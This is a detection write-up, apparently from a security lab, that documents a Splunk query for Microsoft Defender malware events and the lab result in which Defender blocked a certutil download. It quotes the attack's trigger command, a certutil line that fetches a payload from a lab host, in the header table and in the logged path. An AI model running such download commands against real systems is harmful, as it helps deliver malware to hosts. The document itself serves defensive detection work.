# DET-003: Microsoft Defender malware detection

| | |
|---|---|
| **MITRE ATT&CK** | [T1105 Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/) (in this test) |
| **Data source** | `Microsoft-Windows-Windows Defender/Operational`: 1116 (detected), 1117 (action taken) |
| **Triggered by** | Attack #3a: `certutil.exe -urlcache -split -f http://192.168.50.20:8080/payload.txt ...` |
| **Severity** | Follows Defender's severity (here: **Severe**) |

## Logic
Every Defender detection/action, with key fields extracted by `rex`, because the Windows add-on does not parse the Defender channel.

## SPL
```spl
index=wineventlog source="*Windows Defender/Operational" (EventCode=1116 OR EventCode=1117)
| rex "Name='Threat Name'>(?<threat_name>[^<]+)"
| rex "Name='Severity Name'>(?<severity>[^<]+)"
| rex "Name='Action Name'>(?<action>[^<]+)"
| rex "Name='Path'>(?<path>[^<]+)"
| rex field=path "(?<url>https?://[^\s]+)"
| stats min(_time) as first_seen, max(_time) as last_seen, count as events, values(action) as actions, values(url) as urls by host, threat_name, severity, path
| eval first_seen=strftime(first_seen, "%F %T"), last_seen=strftime(last_seen, "%F %T")
| table first_seen, last_seen, host, threat_name, severity, actions, urls, path, events
```

## Result in the lab
| Field | Value |
|---|---|
| Threat | `Trojan:Win32/Ceprolad.A` (Defender's name for certutil download abuse) |
| Severity | Severe |
| Action | Remove (success) |
| Path | `CmdLine:_C:\Windows\System32\certutil.exe -urlcache -split -f http://192.168.50.20:8080/payload.txt ...` |
| IOC | `http://192.168.50.20:8080/payload.txt` |

Defender blocked the process **at launch** based on its command line, so PowerShell reported *"Program 'certutil.exe' failed to run: Access is denied"* and **no Sysmon events** were produced.

## Coverage gap found
Initially the Defender log was **not forwarded**: the detection existed only on the victim. The Defender channel was added to `inputs.conf`, and past events were picked up on restart.
